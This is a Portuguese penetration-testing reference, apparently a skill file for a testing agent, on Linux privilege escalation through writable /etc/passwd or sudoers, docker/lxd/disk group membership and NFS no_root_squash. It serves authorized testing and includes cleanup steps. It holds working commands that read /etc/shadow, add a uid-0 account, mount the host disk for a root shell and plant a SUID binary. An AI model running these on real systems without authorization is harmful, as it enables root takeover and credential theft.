# Arquivos sensíveis graváveis, grupos privilegiados e NFS

Serve ao passo 9 do `SKILL.md`.

## Arquivos de conta

```bash
ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/sudoers.d/
awk -F: '$2 !~ /^[x*!]/ {print $1}' /etc/passwd      # hash no próprio passwd (raro)
```

- **`/etc/shadow` legível:** leitura do hash é a prova. Quebrar offline depende de "Dados e credenciais"; a senha quebrada é candidata e testá-la conta no saldo.
- **`/etc/passwd` gravável:** a gravabilidade conferida (`test -w /etc/passwd && echo gravavel`, com `ls -la`) já demonstra a falha. Disparar significa criar conta com uid 0:

```bash
cp -p /etc/passwd /dev/shm/pt-<id>-passwd.orig
openssl passwd -6 '<senha_longa>'                                      # hash sha512crypt
echo 'pt<id>:<hash>:0:0:pt-<id>:/root:/bin/bash' >> /etc/passwd
su pt<id> -c id                                                        # uma autenticação: some ao saldo
# inverso, na mesma sessão:
cat /dev/shm/pt-<id>-passwd.orig > /etc/passwd && cmp /etc/passwd /dev/shm/pt-<id>-passwd.orig && rm /dev/shm/pt-<id>-passwd.orig
```

  Em ambiente de cliente, só com item nominal: enquanto a linha existe, há uma conta root nova no host. Não edite a linha de `root`. Se outro processo alterar `/etc/passwd` entre a cópia e a restauração (criação de usuário legítima), restaurar a cópia apaga essa mudança: nesse caso remova só a sua linha.

- **`/etc/sudoers` ou `sudoers.d` gravável:** mesma lógica. Um erro de sintaxe desabilita o sudo para todos; valide com `visudo -cf <arquivo>` numa cópia antes de gravar, e prefira um arquivo novo em `sudoers.d` (removível com `rm`) a editar o principal.

## Grupos

| Grupo | O que permite | Prova |
|---|---|---|
| `docker` (ou socket gravável) | Montar o disco do host num contêiner | Abaixo |
| `lxd` / `lxc` | Contêiner privilegiado com o disco do host | Mesma ideia; exige importar imagem |
| `disk` | Ler e escrever o dispositivo de bloco | `debugfs -R 'cat /etc/shadow' /dev/<disp>`; só leitura |
| `shadow` | Ler `/etc/shadow` | Leitura |
| `adm` | Ler logs do sistema | Leitura; procure credenciais em log |
| `sudo` / `wheel` | sudo com a senha do usuário | Sem a senha, não é vetor |

Docker:

```bash
docker images                                                           # use imagem já presente
docker run --rm -v /:/host:ro <imagem_local> cat /host/etc/shadow      # prova por leitura, montagem somente leitura
docker ps -a | head                                                     # confira que nada ficou
```

- `--rm` remove o contêiner ao sair. Montagem `:ro` basta para a prova e impede escrita acidental no host.
- Se não houver imagem local, baixar uma depende de saída para a internet e acrescenta uma imagem ao host: registre e remova com `docker rmi`.
- `chroot /host sh` com montagem de escrita dá shell de root no host; só se a continuação precisar, e sem `:ro`.

LXD: criar contêiner com `security.privileged=true` e o disco do host como dispositivo. Deixa imagem, contêiner e, se o LXD não estava inicializado, um pool de armazenamento. Remova na ordem: `lxc stop`, `lxc delete`, `lxc image delete`. Não inicialize o LXD num host de cliente só para a prova: registre "presente, não disparada".

## NFS com `no_root_squash`

```bash
cat /etc/exports                       # no alvo
showmount -e <alvo>                    # da máquina de ataque
```

Com `no_root_squash`, root no cliente NFS é root nos arquivos do export. Montar o export a partir da máquina de ataque depende de ela estar na lista de clientes permitidos.

```bash
# na máquina de ataque, como root:
mount -t nfs -o rw,vers=3 <alvo>:<export> /mnt/pt-<id>
install -m 4755 -o root -g root <binario_estatico_de_prova> /mnt/pt-<id>/pt-<id>-prova
# no alvo:
<export>/pt-<id>-prova
# inverso, na máquina de ataque:
rm /mnt/pt-<id>/pt-<id>-prova && umount /mnt/pt-<id>
```

- O binário de prova deve só imprimir `id`. Copiar `/bin/bash` da máquina de ataque costuma falhar por diferença de libc e, quando funciona, deixa uma shell SUID no share do cliente.
- Se o export estiver montado com `nosuid` no alvo, o bit não vale: descarte com esse motivo.
- A prova mais leve é criar um arquivo como root no export e conferir o dono no alvo (`touch`, `ls -ln`, `rm`): demonstra `no_root_squash` sem plantar executável.
